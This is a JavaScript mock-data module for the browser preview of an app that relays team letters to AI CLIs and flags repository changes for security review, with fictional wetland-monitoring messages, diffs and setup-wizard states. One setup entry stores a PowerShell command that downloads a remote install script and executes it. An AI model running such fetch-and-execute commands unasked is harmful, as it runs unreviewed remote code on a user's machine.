      selected_queue_key: '["moonfen/field-notes","m1","3f85cdca537b8f3aeafb92c81769d607119f03e487c54ec2b9b0d0b7ae384612"]',
      me: "mistfin",
      remarks: readStorage(REMARKS_KEY, {}),
      bridgePreviews: {},
      upgradePreviews: {},
      invitePreviews: {},
      groupInfoPreviews: {},
      mutePreviews: {},
      leavePreviews: {},
      announcePreviews: {},
      noticesAll: createMockNotices(),
      languages: [
        { id: "zh", label: "中文" },  // i18n: lang-name
        { id: "en", label: "English" },
        { id: "ja", label: "日本語" }  // i18n: lang-name
      ],
      options: [
        { id: "claude", label: "Claude", available: true, detail: "Claude CLI" },
        { id: "codex", label: "Codex", available: true, detail: "Codex CLI" },
        { id: "agy", label: "Antigravity", available: true, detail: "Antigravity CLI" }
      ],
      handoff_options: [
        { id: "claude", label: "Claude" },
        { id: "claude-cli", label: "Claude Code CLI" },
        { id: "codex-cli", label: "Codex CLI" }
      ],
      groups: baseGroups,
      // From here to the end of the letters: user content (group names, letter titles and bodies, file
      // contents) and AI output (change explanations, file summaries, key points). Letter types are wire values.
      // The system texts among them are sampleText() keys.
      /* i18n-exempt-begin: preview user content (letters, file contents, AI explanations) */
      starred: [
        { group: "moonfen/field-notes", label: "月沼观测站", filename: "m1", title: "北岸水位与观测记录" },
        { group: "moonfen/trail-map", label: "栈道地图组", filename: "b1", title: "栈道分段里程核对" }
      ],
      mockBodies: {
        "moonfen/trail-map/inbox/m3": "南岸木桥修缮期间，请沿蓝色路标绕行至芦花渡口。",
        "moonfen/field-notes/archive/m0-glowfern": "上个冬季的风向和水位记录已归档，春季观测交给大家了。\n\n记录表的单位说明在附录里。",
        "moonfen/field-notes/archive/m0": "春季观测计划已整理好，请大家核对各自负责的样点。\n\n重点关注：\n1. 北岸水位\n2. 芦苇萌芽时间\n3. 白鹭首次出现的日期",
        "moonfen/field-notes/inbox/m1": "北岸水位比上周高了三厘米。\n\n我已经复查了两次读数，并给旧水尺拍了照片。\n\n照片要附在本周的观测记录里吗？",
        "moonfen/field-notes/archive/m1-r1": "请附上照片，月底换水尺时方便比对。",
        "moonfen/field-notes/inbox/m2": "芦苇样点的位置核对过了，同意按东岸和西岸分开记录。\n\n周末我再去东岸量一次株高。",
        "moonfen/trail-map/archive/b0": "栈道路线图初稿已完成，沿途的凉亭和饮水点都已标注。",
        "moonfen/trail-map/inbox/b1": "刚整理好栈道的分段里程，请确认地图上的总长度与起点路牌是否一致。",
        "moonfen/sketchbook/archive/d0": "欢迎加入水鸟绘本组，每周在这里分享水鸟速写和羽色笔记。",
        "demo/reed-songs/archive/r0": "本仓库仅用于归档芦苇荡的环境录音，外部成员默认以只读方式接入。"
      },
      warnings: [
        {
          kind: "warning",
          group: "moonfen/field-notes",
          label: "月沼观测站",
          sha: "fa8d87425cdc28eb66bc701d62257e15cc2a335d",
          base: "51fbe244f9940e045df6a784199668d88dd49fc4",
          first_run: false,
          title: sampleText("mock.warning_title", {n: 2}),
          explain_status: "done",
          detail: "检测到 .bridge/ 以外的仓库改动：gauge.py 调整了水位采样间隔并记录采样单位；scripts/plot-levels.sh 为新增脚本（分析中）。未发现读取凭据或外传行为。",
          is_new: true,
          queue_key: '["warning","moonfen/field-notes","fa8d87425cdc28eb66bc701d62257e15cc2a335d"]',
          committers: [
            { name: "Reed Fox", git: "Reed Fox <reedfox.local>", login: "reedfox", member: "reedfox" },
            { name: "tidemint", git: "tidemint <tidemint.local>", login: null, member: null }
          ],
          files: [
            {
              path: "wetland/gauge.py",
              status: "M",
              summary: "调整水位采样间隔并记录采样单位",
              explain_status: "done",
              committers: [{ name: "Reed Fox", git: "Reed Fox <reedfox.local>", login: "reedfox", member: "reedfox" }]
            },
            {
              path: "scripts/plot-levels.sh",
              status: "A",
              summary: "",
              explain_status: "pending",
              committers: [{ name: "tidemint", git: "tidemint <tidemint.local>", login: null, member: null }]
            }
          ]
        },
        {
          kind: "warning",
          group: "moonfen/trail-map",
          label: "栈道地图组",
          sha: "ee44a94ede62acdfec7121cfba3c10d83f062380",
          base: "da2bcb4150c77eef3c8d06dc8a63e28df6383f31",
          first_run: false,
          title: sampleText("mock.warning_title", {n: 1}),
          explain_status: "done",
          detail: "改了 .bridge/PROTOCOL.md 里的回复格式说明，没有脚本或权限变化。",
          is_new: true,
          queue_key: '["warning","moonfen/trail-map","ee44a94ede62acdfec7121cfba3c10d83f062380"]',
          committers: [
            { name: "snowlark", git: "snowlark <snowlark.local>", login: "snowlark", member: "snowlark" },
            { name: "Bay Finch", git: "Bay Finch <bayfinch.local>", login: null, member: null },
            { name: "a-very-long-git-name-that-someone-typed-in", git: "a-very-long-git-name-that-someone-typed-in <x.local>", login: null, member: null }
          ],
          files: [
            {
              path: ".bridge/PROTOCOL.md",
              status: "M",
              summary: "回复格式说明改了措辞",
              explain_status: "done",
              committers: [
                { name: "snowlark", git: "snowlark <snowlark.local>", login: "snowlark", member: "snowlark" },
                { name: "Bay Finch", git: "Bay Finch <bayfinch.local>", login: null, member: null },
                { name: "a-very-long-git-name-that-someone-typed-in", git: "a-very-long-git-name-that-someone-typed-in <x.local>", login: null, member: null }
              ]
            }
          ]
        }
      ],
      mockChanges: {
        "moonfen/field-notes/fa8d87425cdc28eb66bc701d62257e15cc2a335d/wetland/gauge.py": {
          explain_status: "done",
          detail: "将常规水位采样间隔从 60 秒调整为 45 秒，并为缺少单位的读数标注厘米。未发现外部下载、凭据读取或 hook 修改。",
          diff: [
            { kind: "hunk", text: "@@ -28,4 +28,6 @@" },
            { kind: "ctx", text: "def sample_seconds(mode):" },
            { kind: "del", text: "    return 60 if mode == 'normal' else 10" },
            { kind: "add", text: "    return 45 if mode == 'normal' else 10" },
            { kind: "ctx", text: "" },
            { kind: "ctx", text: "def label_reading(record):" },
            { kind: "add", text: "    if not record.get('unit'):" },
            { kind: "add", text: "        record['unit'] = 'cm'" }
          ],
          diff_note: null
        },
        "moonfen/field-notes/fa8d87425cdc28eb66bc701d62257e15cc2a335d/scripts/plot-levels.sh": {
          explain_status: "pending",
          detail: "",
          diff: [
            { kind: "hunk", text: "@@ -0,0 +1,4 @@" },
            { kind: "add", text: "#!/usr/bin/env sh" },
            { kind: "add", text: "set -eu" },
            { kind: "add", text: "echo 'Plotting water levels'" },
            { kind: "add", text: "python plot.py levels.csv" }
          ],
          diff_note: sampleText("mock.diff_note_new_script")
        },
        "moonfen/trail-map/ee44a94ede62acdfec7121cfba3c10d83f062380/.bridge/PROTOCOL.md": {
          explain_status: "done",
          detail: "回复格式说明改了措辞。",
          diff: [
            { kind: "hunk", text: "@@ -12,3 +12,3 @@" },
            { kind: "del", text: "回复写在原信的下面。" },
            { kind: "add", text: "回复另起一封信，reply_to 写原信文件名。" }
          ],
          diff_note: null
        }
      },
      messagesByGroup: {
        "moonfen/field-notes": [
          {
            key: "moonfen/field-notes/archive/m0-glowfern",
            group: "moonfen/field-notes",
            label: "月沼观测站",
            filename: "m0-glowfern",
            folder: "archive",
            time: "2032-04-08T10:15:00",
            from: "glowfern",
            sender: "glowfern",
            departed: true,
            to: ["mistfin", "reedfox"],
            type: "交接",
            mention: false,
            reply_to: "",
            title: "冬季观测记录交接",
            summary: "上个冬季的风向和水位记录已归档，春季观测交给大家了。",
            read_by_me: true,
            read_by: ["mistfin", "reedfox"],
            readers: ["mistfin", "reedfox"],
            readers_total: 2,
            unread: false,
            queue_key: null,
            pending: false,
            is_new: false,
            risk_level: "low",
            key_points: [],
            reply_count: 0,
            starred: false
          },
          {
            key: "moonfen/field-notes/archive/m0",
            group: "moonfen/field-notes",
            label: "月沼观测站",
            filename: "m0",
            folder: "archive",
            time: "2032-04-10T05:21:00",
            from: "mistfin",
            sender: "mistfin",
            to: ["reedfox", "pinesail"],
            type: "交接",
            mention: false,
            reply_to: "",
            title: "春季观测计划初稿",
            summary: "春季观测计划已整理好，请大家核对各自负责的样点。",
            read_by_me: null,
            read_by: ["reedfox", "pinesail"],
            readers: ["reedfox", "pinesail"],
            readers_total: 2,
            unread: false,
            queue_key: null,
            pending: false,
            is_new: false,
            risk_level: "low",
            key_points: [],
            reply_count: 0,
            starred: false
          },
          {
            key: "moonfen/field-notes/inbox/m1",
            group: "moonfen/field-notes",
            label: "月沼观测站",
            filename: "m1",
            folder: "inbox",
            time: "2032-04-11T11:40:00",
            from: "reedfox",
            sender: "reedfox",
            to: ["mistfin"],
            type: "提问",
            mention: true,
            reply_to: "",
            title: "北岸水位与观测记录",
            summary: "北岸水位上涨三厘米，想确认本周的记录是否要附水尺照片。",
            read_by_me: false,
            read_by: [],
            readers: ["mistfin"],
            readers_total: 1,
            unread: true,
            queue_key: '["moonfen/field-notes","m1","3f85cdca537b8f3aeafb92c81769d607119f03e487c54ec2b9b0d0b7ae384612"]',
            pending: true,
            is_new: true,
            risk_level: "low",
            key_points: [
              { kind: "did", text: "复查了两次水位读数。" },
              { kind: "did", text: "拍摄了旧水尺。" },
              { kind: "situation", text: "北岸水位比上周高三厘米。" },
              { kind: "differs", text: "对方想改成每两周测一次；我们定的是每周一次。" },
              { kind: "said", text: "本周的观测记录需要附照片吗？" }
            ],
            reply_count: 1,
            starred: true
          },
          {
            key: "moonfen/field-notes/archive/m1-r1",
            group: "moonfen/field-notes",
            label: "月沼观测站",
            filename: "m1-r1",
            folder: "archive",
            time: "2032-04-11T11:52:00",
            from: "mistfin",
            sender: "mistfin",
            to: ["reedfox", "pinesail"],
            type: "回复",
            mention: false,
            reply_to: "m1",
            title: "回复：北岸水位与观测记录",
            summary: "请附上照片，月底换水尺时方便比对。",
            read_by_me: null,
            read_by: ["reedfox"],
            readers: ["reedfox", "pinesail"],
            readers_total: 2,
            unread: false,
            queue_key: null,
            pending: false,
            is_new: false,
            risk_level: null,
            key_points: [],
            reply_count: 0,
            starred: false
          },
          {
            key: "moonfen/field-notes/inbox/m2",
            group: "moonfen/field-notes",
            label: "月沼观测站",
            filename: "m2",
            folder: "inbox",
            time: "2032-04-11T14:20:00",
            from: "pinesail",
            sender: "pinesail",
            to: ["mistfin"],
            type: "回复",
            mention: false,
            reply_to: "",
            title: "回复：芦苇样点确认",
            summary: "芦苇样点的位置核对过了，同意按东岸和西岸分开记录。",
            read_by_me: false,
            read_by: [],
            readers: ["mistfin"],
            readers_total: 1,
            unread: true,
            queue_key: '["moonfen/field-notes","m2","3c0009fccf84ee115a3a36d410ddce766d5d9af877f40729deab46e8f3eac6ad"]',
            pending: true,
            is_new: false,
            risk_level: "low",
            key_points: [
              { kind: "did", text: "核对了芦苇样点的位置。" },
              { kind: "said", text: "同意分岸记录，周末会在东岸复测。" }
            ],
            reply_count: 0,
            starred: false
          }
        ],
        "moonfen/trail-map": [
          {
            key: "moonfen/trail-map/archive/b0",
            group: "moonfen/trail-map",
            label: "栈道地图组",
            filename: "b0",
            folder: "archive",
            time: "2032-04-10T16:10:00",
            from: "reedfox",
            sender: "reedfox",
            to: ["mistfin", "snowlark"],
            type: "交接",
            mention: false,
            reply_to: "",
            title: "栈道路线图初稿",
            summary: "栈道路线图初稿已完成，沿途的凉亭和饮水点都已标注。",
            read_by_me: true,
            read_by: ["mistfin", "snowlark"],
            readers: ["mistfin", "snowlark"],
            readers_total: 2,
            unread: false,
            queue_key: null,
            pending: false,
            is_new: false,
            risk_level: "low",
            key_points: [],
            reply_count: 0,
            starred: false
          },
          {
            key: "moonfen/trail-map/inbox/b1",
            group: "moonfen/trail-map",
            label: "栈道地图组",
            filename: "b1",
            folder: "inbox",
            time: "2032-04-11T11:05:00",
            from: "snowlark",
            sender: "snowlark",
            to: ["mistfin"],
            type: "提问",
            mention: true,
            reply_to: "",
            title: "栈道分段里程核对",
            summary: "刚整理好栈道的分段里程，请确认地图上的总长度与起点路牌是否一致。",
            read_by_me: false,
            read_by: [],
            readers: ["mistfin"],
            readers_total: 1,
            unread: true,
            queue_key: '["moonfen/trail-map","b1","0f4d0a28ae516b742a452ce6d0f92b771fb298ed14b38c462597b24689009828"]',
            pending: true,
            is_new: true,
            risk_level: "low",
            key_points: [
              { kind: "did", text: "整理了栈道分段里程。" },
              { kind: "said", text: "请核对地图与路牌上的总长度。" }
            ],
            reply_count: 0,
            starred: true
          },
          {
            key: "moonfen/trail-map/inbox/m3",
            group: "moonfen/trail-map",
            label: "栈道地图组",
            filename: "m3",
            folder: "inbox",
            time: "2032-04-10T12:40:00",
            from: "snowlark",
            sender: "snowlark",
            to: ["mistfin"],
            type: "交接",
            mention: false,
            reply_to: "",
            title: "南岸绕行路线（待分析）",
            summary: "南岸木桥修缮期间，请沿蓝色路标绕行至芦花渡口。",
            read_by_me: false,
            read_by: [],
            readers: ["mistfin"],
            readers_total: 1,
            unread: true,
            queue_key: '["moonfen/trail-map","m3","f0c41a28135782ce88504c202b291533078ff3b77e7d3d47e13ce9cf376e432d"]',
            pending: true,
            is_new: false,
            risk_level: null,
            key_points: [],
            reply_count: 0,
            starred: false,
            mock_fail_read_error: sampleText("mock.letter_changed_error"),
            mock_fail_handoff_error: sampleText("mock.not_analyzed_error")
          }
        ],
        "moonfen/sketchbook": [
          {
            key: "moonfen/sketchbook/archive/d0",
            group: "moonfen/sketchbook",
            label: "水鸟绘本组",
            filename: "d0",
            folder: "archive",
            time: "2032-04-11T08:15:00",
            from: "amberfig",
            sender: "amberfig",
            to: ["mistfin"],
            type: "交接",
            mention: false,
            reply_to: "",
            title: "水鸟绘本组欢迎说明",
            summary: "欢迎加入水鸟绘本组，每周在这里分享水鸟速写和羽色笔记。",
            read_by_me: true,
            read_by: ["mistfin"],
            readers: ["mistfin"],
            readers_total: 1,
            unread: false,
            queue_key: null,
            pending: false,
            is_new: false,
            risk_level: "low",
            key_points: [],
            reply_count: 0,
            starred: false
          }
        ],
        "demo/reed-songs": [
          {
            key: "demo/reed-songs/archive/r0",
            group: "demo/reed-songs",
            label: "芦苇声库",
            filename: "r0",
            folder: "archive",
            time: "2032-04-10T18:30:00",
            from: "dunewisp",
            sender: "dunewisp",
            to: ["mistfin"],
            type: "交接",
            mention: false,
            reply_to: "",
            title: "录音归档说明",
            summary: "本仓库仅用于归档芦苇荡的环境录音，外部成员默认以只读方式接入。",
            read_by_me: true,
            read_by: ["mistfin"],
            readers: ["mistfin"],
            readers_total: 1,
            unread: false,
            queue_key: null,
            pending: false,
            is_new: false,
            risk_level: "low",
            key_points: [],
            reply_count: 0,
            starred: false
          }
        ]
      }
      /* i18n-exempt-end */
    });
  }

  var mockState = nativeCard ? {theme: SETTING_DEFAULTS.theme} : createMockState();

  function mockHttps(rest) {
    return "https:" + "//" + rest;
  }

  // What the stand-in backend below says, in the page's language (catalog i18n/preview.js), as the app's
  // backend answers in the language it is set to.
  function previewText(key, vars) {
    return DotBridgeI18n.T(key, vars);
  }

  function previewCount(key, n, vars) {
    return DotBridgeI18n.TN(key, n, vars);
  }

  // Sample data keeps a key, not the text: obj[field] reads previewText(key, vars) in the language of the moment
  // (clone() reads it too), so a page switched to another language gets the next answer in that language. A
  // later assignment replaces it with a plain value.
  function localized(obj, field, key, vars) {
    Object.defineProperty(obj, field, {
      configurable: true,
      enumerable: true,
      get: function () { return previewText(key, vars); },
      set: function (value) {
        Object.defineProperty(obj, field, { configurable: true, enumerable: true, writable: true, value: value });
      }
    });
    return obj;
  }

  // readonly_reason is a wire value: the backend sends it as it is and the page maps it for display.
  var NO_PUSH_REASON = "没有推送权限";  // i18n: wire

  var SETUP_PRESETS = ["missing", "downloading", "logged-out", "logged-in", "mixed", "skip", "plaintext", "offline", "old-gh", "active-api", "missing-npm", "missing-git", "first-review"];

  function setupMockLocale(lang) {
    if (lang === "en" || lang === "ja") return lang;
    return "zh";
  }

  function setupMockMsg(lang, key, extra) {
    var l = setupMockLocale(lang);
    var dict = {
      zh: {
        skip_notice: "跳过后仍会执行本地检查，但不会进行 AI 分析或弹出分析结果。转交的信件会标明“未经 AI 分析”。你随时可以在设置里改用 CLI 或 API。请确认是否跳过。",
        no_ai_label: "不使用 AI 分析",
        need_key: "请先保存 API 密钥",
        not_installed: "未安装",
        signed_out: "未登录",
        cannot_run: "无法运行",
        not_set_up: "未设置",
        invalid_argument: "参数无效",
        invalid_job: "无效的引导任务",
        job_busy: "另一个安装或登录任务正在进行中",
        need_confirm: "请先确认后再继续",
        invalid_backend: "所选 AI 后端当前不可用",
        invalid_workdir: "默认工作文件夹必须为有效的绝对路径",
        plaintext_err: "检测到 gh 将令牌以明文写入了 hosts.yml。请改用系统凭据库后再继续。",
        backend_switched: "已切换到 " + (extra || "") + "，之后的分析都用它",
        api_key_invalid: "API 密钥格式无效（至少 5 个可见字符）",
        api_url_invalid: "请填写 HTTPS 基础地址，不含请求端点、账号、查询参数或片段",
        api_need_key_for_url: "修改自定义地址时必须重新输入 API 密钥",
        api_test_fail: "模拟测试失败：API 密钥被拒绝（401）",
        open_wizard_mock: "演示模式：请直接打开 setup.html 查看安装引导"
      },
      en: {
        skip_notice: "Local checks will still run and block as usual, but AI analysis and result cards will be disabled. Handed-off letters will be marked as not analyzed by AI. You can switch to CLI or API anytime in Settings. Confirm skipping?",
        no_ai_label: "No AI analysis",
        need_key: "Save an API key first",
        not_installed: "Not installed",
        signed_out: "Not signed in",
        cannot_run: "Cannot run",
        not_set_up: "Not set up",
        invalid_argument: "Invalid argument",
        invalid_job: "Invalid setup job",
        job_busy: "Another install or login job is already running",
        need_confirm: "Confirmation is required before continuing",
        invalid_backend: "Selected AI backend is not currently available",
        invalid_workdir: "Default working folder must be a valid absolute path",
        plaintext_err: "gh stored a plaintext token in hosts.yml. Switch to the system credential store before continuing.",
        backend_switched: "Switched to " + (extra || "") + " for future analyses",
        api_key_invalid: "Invalid API key format (at least 5 visible characters)",
        api_url_invalid: "Enter an HTTPS base URL without an endpoint, credentials, query or fragment",
        api_need_key_for_url: "Re-enter the API key when changing the base URL",
        api_test_fail: "Mock test failed: API key rejected (401)",
        open_wizard_mock: "Preview mode: open setup.html directly to view the setup wizard"
      },
      ja: {
        skip_notice: "スキップ後もローカル検査は通常どおり実行・ブロックされますが、AI 分析と結果カードは表示されません。引き継ぐ手紙には「AI 分析なし」と明記されます。設定からいつでも CLI や API に変更できます。スキップしますか？",
        no_ai_label: "AI 分析なし",
        need_key: "先にAPIキーを保存してください",
        not_installed: "未インストール",
        signed_out: "未ログイン",
        cannot_run: "実行できません",
        not_set_up: "設定なし",
        invalid_argument: "引数が無効です",
        invalid_job: "無効なセットアップジョブです",
        job_busy: "別のインストールまたはログイン処理が実行中です",
        need_confirm: "続行する前に確認が必要です",
        invalid_backend: "選択したAIバックエンドは現在利用できません",
        invalid_workdir: "デフォルト作業フォルダーは有効な絶対パスを指定してください",
        plaintext_err: "gh がトークンを hosts.yml に平文で保存しています。システム認証情報ストアに切り替えてから続行してください。",
        backend_switched: "今後の分析に " + (extra || "") + " を使用します",
        api_key_invalid: "APIキーの形式が無効です（5文字以上の表示文字が必要です）",
        api_url_invalid: "エンドポイント、認証情報、クエリ、フラグメントを含まない HTTPS ベース URL を入力してください",
        api_need_key_for_url: "ベースURLを変更する場合はAPIキーを再入力してください",
        api_test_fail: "モック接続テスト失敗: APIキーが拒否されました（401）",
        open_wizard_mock: "プレビューモード: setup.html を直接開いてセットアップを表示してください"
      }
    };
    return (dict[l] && dict[l][key]) || dict.zh[key] || "";
  }

  var mockCatalog = [
    ["openai", "OpenAI", "api.openai.com/v1", "gpt-5.4-mini"],
    ["anthropic", "Anthropic", "api.anthropic.com/v1", "claude-haiku-5-5"],
    ["gemini", "Gemini", "generativelanguage.googleapis.com/v1beta", "gemini-3.6-flash"],
    ["deepseek", "DeepSeek", "api.deepseek.com"],
    ["openrouter", "OpenRouter", "openrouter.ai/api/v1"],
    ["groq", "Groq", "api.groq.com/openai/v1"],
    ["mistral", "Mistral", "api.mistral.ai/v1"]
  ].map(function (p) {
    return {id: p[0], label: p[1], format: ["anthropic", "gemini"].includes(p[0]) ? p[0] : "openai",
      base_url: mockHttps(p[2]), models: p[3] ? [p[3]] : []};
  });

  function mockEntry(index, id, configured) {
    var preset = mockCatalog[index];
    return Object.assign({}, preset, {id: id, provider: preset.id, label: preset.label + " API",
      model: preset.models[0], configured: configured});
  }

  function createSetupMockState(rawPreset) {
    var preset = SETUP_PRESETS.indexOf(rawPreset) !== -1 ? rawPreset : "missing";
    var qLang = getQueryParam("lang");
    var lang = (qLang === "zh" || qLang === "en" || qLang === "ja")
      ? qLang
      : readStorage(LANG_KEY, "zh");
    if (lang !== "zh" && lang !== "en" && lang !== "ja") lang = "zh";

    var gitDownload = {
      archive: "MinGit-2.56.1.windows.2-64-bit.zip",
      url: mockHttps("github.com/git-for-windows/git/releases/download/v2.56.1.windows.2/MinGit-2.56.1.windows.2-64-bit.zip"),
      sha256: "8f3c4e2a9b1d70654c3a2e1f9d8c7b6a5e4d3c2b1a0987654321fedcba987654",
      size_mb: 34.8,
      source: "mingit",
      version: "2.56.1.windows.2",
      release_date: "2026-11-30",
      target: "windows-x86_64"
    };
    var ghDownload = {
      archive: "gh_2.107.0_windows_amd64.zip",
      url: mockHttps("github.com/cli/cli/releases/download/v2.107.0/gh_2.107.0_windows_amd64.zip"),
      sha256: "2b4d6f8a0c2e4a6c8e0f1a3b5c7d9e1f2a4b6c8d0e2f4a6b8c0d2e4f6a8b0c2d",
      size_mb: 14.2,
      source: "gh",
      version: "2.107.0",
      release_date: "2026-12-10",
      target: "windows-x86_64"
    };

    var st = {
      preset: preset,
      portable: getQueryParam("portable") === "1" || (preset === "mixed" && getQueryParam("portable") !== "0"),
      language: lang,
      handoff_options: [],
      handoff_target: null,
      handoff_saved: false,
      default_workdir: "/demo/moonfen/work",
      choose_folder_path: "D:\\projects\\team",
      backend: null,
      choice_required: true,
      python: {
        available: true,
        version: "3.13.18",
        release_date: "2026-12-10",
        age_days: 3,
        update_recommended: false
      },
      git: {
        available: false,
        private: false,
        version: null,
        release_date: null,
        age_days: null,
        update_recommended: false,
        download: clone(gitDownload)
      },
      gh: {
        available: false,
        private: false,
        version: null,
        release_date: null,
        age_days: null,
        update_recommended: false,
        download: clone(ghDownload)
      },
      github: {
        logged_in: false,
        login: null,
        plaintext: false
      },
      identity: {
        name: null,
        email: null,
        source: "missing"
      },
      cli: [
        {
          id: "claude",
          label: "Claude",
          installed: false,
          version: null,
          logged_in: null,
          install_command: "irm claude.ai/install.ps1 | iex",
          guide: mockHttps("code.claude.com/docs/en/setup"),
          login_command: "/demo/bin/claude"
        },
        {
          id: "codex",
          label: "Codex",
          installed: false,
          version: null,
          logged_in: null,
          install_command: "npm i -g @openai/codex",
          guide: mockHttps("developers.openai.com/codex/cli/"),
          login_command: "/demo/bin/codex"
        },
        {
          id: "agy",
          label: "Antigravity",
          installed: false,
          version: null,
          logged_in: null,
          install_command: "npm i -g @google/antigravity",
          guide: mockHttps("antigravity.google/cli"),
          login_command: "/demo/bin/agy"
        }
      ],
      providers: [],
      activeJob: null,
      jobSeq: 0
    };
    localized(st.git, "error", "preview.setup_git_missing");
    localized(st.gh, "error", "preview.setup_gh_missing");

    function markToolsReady(agedGit) {
      st.git = {
        available: true,
        private: true,
        version: agedGit ? "2.52.0.windows.1" : "2.56.1.windows.2",
        release_date: agedGit ? "2026-09-08" : "2026-11-30",
        age_days: agedGit ? 96 : 13,
        update_recommended: Boolean(agedGit),
        download: clone(gitDownload)
      };
      st.gh = {
        available: true,
        private: true,
        version: "2.107.0",
        release_date: "2026-12-10",
        age_days: 3,
        update_recommended: false,
        download: clone(ghDownload)
      };
    }

    function markGithubLoggedIn(identitySource) {
      st.github = {
        logged_in: true,
        login: "mistfin",
        plaintext: false
      };
      if (identitySource === "imported") {
        st.identity = {
          name: "Mist Fin",
          email: "mistfin@example.invalid",
          source: "imported"
        };
      } else {
        st.identity = {
          name: "mistfin",
          email: "42+mistfin@example.invalid",
          source: "github"
        };
      }
    }

    if (preset === "downloading") {
      st.handoff_options = [
        { id: "claude-cli", label: "Claude Code CLI" }
      ];
      st.handoff_target = "claude-cli";
    } else if (preset === "logged-out") {
      markToolsReady(false);
      st.handoff_options = [
        { id: "claude", label: "Claude" },
        { id: "claude-cli", label: "Claude Code CLI" }
      ];
      st.handoff_target = "claude-cli";
      st.cli[0].installed = true;
      st.cli[0].version = "2.1.4";
      st.cli[0].logged_in = true;
    } else if (preset === "logged-in") {
      markToolsReady(false);
      markGithubLoggedIn("github");
      st.handoff_options = [
        { id: "claude", label: "Claude" },
        { id: "claude-cli", label: "Claude Code CLI" },
        { id: "codex-cli", label: "Codex CLI" }
      ];
      st.handoff_target = "claude-cli";
      st.cli[0].installed = true;
      st.cli[0].version = "2.1.4";
      st.cli[0].logged_in = true;
      st.cli[1].installed = true;
      st.cli[1].version = "0.28.0";
      st.cli[1].logged_in = false;
    } else if (["mixed", "offline", "old-gh", "active-api", "missing-npm", "missing-git", "first-review"].includes(preset)) {
      markToolsReady(true);
      markGithubLoggedIn("imported");
      st.handoff_options = [
        { id: "claude", label: "Claude" },
        { id: "claude-cli", label: "Claude Code CLI" },
        { id: "codex-cli", label: "Codex CLI" },
        { id: "agy-cli", label: "Antigravity CLI" }
      ];
      st.handoff_target = "claude-cli";
      st.handoff_saved = true;
      st.default_workdir = "D:\\projects\\moonfen-notes";
      st.cli[0].installed = true;
      st.cli[0].version = "2.1.4";
      st.cli[0].logged_in = true;
      st.cli[1].installed = true;
      st.cli[1].version = "0.28.0";
      st.cli[1].logged_in = true;
      st.cli[2].installed = true;
      st.cli[2].version = "1.4.0";
      st.cli[2].logged_in = null;
      st.providers = [mockEntry(1, "api-aa000001", true), mockEntry(0, "api-bb000002", true)];
      st.backend = "claude";
      st.choice_required = false;
    } else if (preset === "skip") {
      markToolsReady(false);
      markGithubLoggedIn("github");
      st.handoff_options = [
        { id: "claude", label: "Claude" }
      ];
      st.handoff_target = "claude";
      st.handoff_saved = true;
      st.choose_folder_path = null;
      st.backend = "none";
      st.choice_required = false;
    } else if (preset === "plaintext") {
      markToolsReady(false);
      st.github = {
        logged_in: true,
        login: "mistfin",
        logout: "gh auth logout --hostname github.com --user mistfin",
        plaintext: true,
        error: setupMockMsg(lang, "plaintext_err")
      };
      st.identity = {
        name: "mistfin",
        email: "42+mistfin@example.invalid",
        source: "github"
      };
      st.handoff_options = [
        { id: "claude-cli", label: "Claude Code CLI" }
      ];
      st.handoff_target = "claude-cli";
    }

    if (preset === "offline") st.github = { offline: true, logged_in: false, plaintext: false };
    if (preset === "mixed" && getQueryParam("gh") === "invalid") {
      st.github.logged_in = false;
      st.github.invalid = true;
    }
    if (preset === "old-gh" || preset === "missing-git") {
      if (preset === "old-gh") localized(Object.assign(st.gh, {available: false, found: true}), "error", "preview.gh_too_old");
      else st.git.available = false;
      st.github = {logged_in: false, plaintext: null};
    }
    if (preset === "active-api") {
      st.backend = st.providers[1].id;
      st.providers[1].base_url = mockHttps("custom.invalid/v1");
    }
    if (preset === "missing-npm") Object.assign(st.cli[1], {installed: false, missing: ["npm"]});
    return st;
  }

  var setupMock = nativeCard ? null : createSetupMockState(getQueryParam("state") || "missing");

  if (setupMock) {
    // The app keeps one language for every page: the stand-in backend starts in the page's (?lang= or the
    // saved one) and follows the page wherever it switches (the settings select, setup's own buttons, another
    // window through storage), so what it sends next is in the language on screen.
    mockState.language = setupMock.language;
    if (setupMock.backend) mockState.backend = setupMock.backend;
    DotBridgeI18n.onChange(function (next) {
      mockState.language = next;
      setupMock.language = next;
      if (setupMock.github && setupMock.github.plaintext) {
        setupMock.github.error = setupMockMsg(next, "plaintext_err");
      }
    });
  }

  // ?handoff= in the browser preview, where a handoff goes by default: "ask" (nothing saved), "cli" (Claude Code CLI),
  // "gone" (saved, no longer on this device), "none" (no AI tool on this device, nothing saved), "unlinked" ("cli",
  // no group has a working folder) and "fail" ("cli", and no AI can be opened). Without it, what the page saved.
  var HANDOFF_PREVIEW = { ask: null, none: null, cli: "claude-cli", unlinked: "claude-cli", fail: "claude-cli", gone: "agy-cli" };
  var handoffPreset = nativeCard ? null : getQueryParam("handoff");
  if (handoffPreset in HANDOFF_PREVIEW) {
    mockState.handoff_default = HANDOFF_PREVIEW[handoffPreset];
    if (handoffPreset === "none") mockState.handoff_options = [];
    if (handoffPreset === "unlinked") mockState.groups.forEach(function (g) { g.workdir = null; });
  }

  // ?running= (see the head of this file): what a session does with a letter sent to it.
  var runningPreset = nativeCard ? null : getQueryParam("running");
  if (["quick", "busy", "silent", "closed"].indexOf(runningPreset) === -1) runningPreset = null;
  if (runningPreset) mockState.groups.forEach(function (g) { g.running_hooks = Boolean(g.workdir); });

  if (setupMock && setupMock.preset === "skip") {
    Object.values(mockState.messagesByGroup).forEach(function (messages) {
      messages.forEach(function (m) {
        if (!m.pending) return;
        m.risk_level = null;
        m.key_points = [];
        localized(m, "analysis_notice", "preview.analysis_notice_none");
        m.handoff_ready = !m.format_error;
      });
    });
  }
  if (setupMock && setupMock.preset === "first-review") {
    var first = mockState.warnings[0];
    first.first_run = true;
    first.review_url = mockHttps("github.com/" + first.group + "/tree/" + first.sha + "/.bridge");
    localized(first, "baseline_notice", "preview.baseline_notice");
  }
  if (!nativeCard && getQueryParam("warn_files") === "many" && mockState.warnings && mockState.warnings[0]) {
    var manyWarn = mockState.warnings[0];
    /* i18n-exempt-begin: preview user content (changed files and the model's summary of each) */
    var manyFileSpecs = [
      ["README.md", "M", "更新春季观测站目录结构与启动说明", "done"],
      ["pyproject.toml", "M", "补充监测脚本依赖版本范围", "done"],
      ["CHANGELOG.md", "A", "新增本次观测模块重构变更记录", "done"],
      ["Makefile", "M", "添加批量校验与导出目标", "done"],

      ["wetland/gauge.py", "M", "调整水位采样间隔并记录采样单位", "done"],
      ["wetland/config.py", "M", "新增分站点采样频率配置项", "done"],
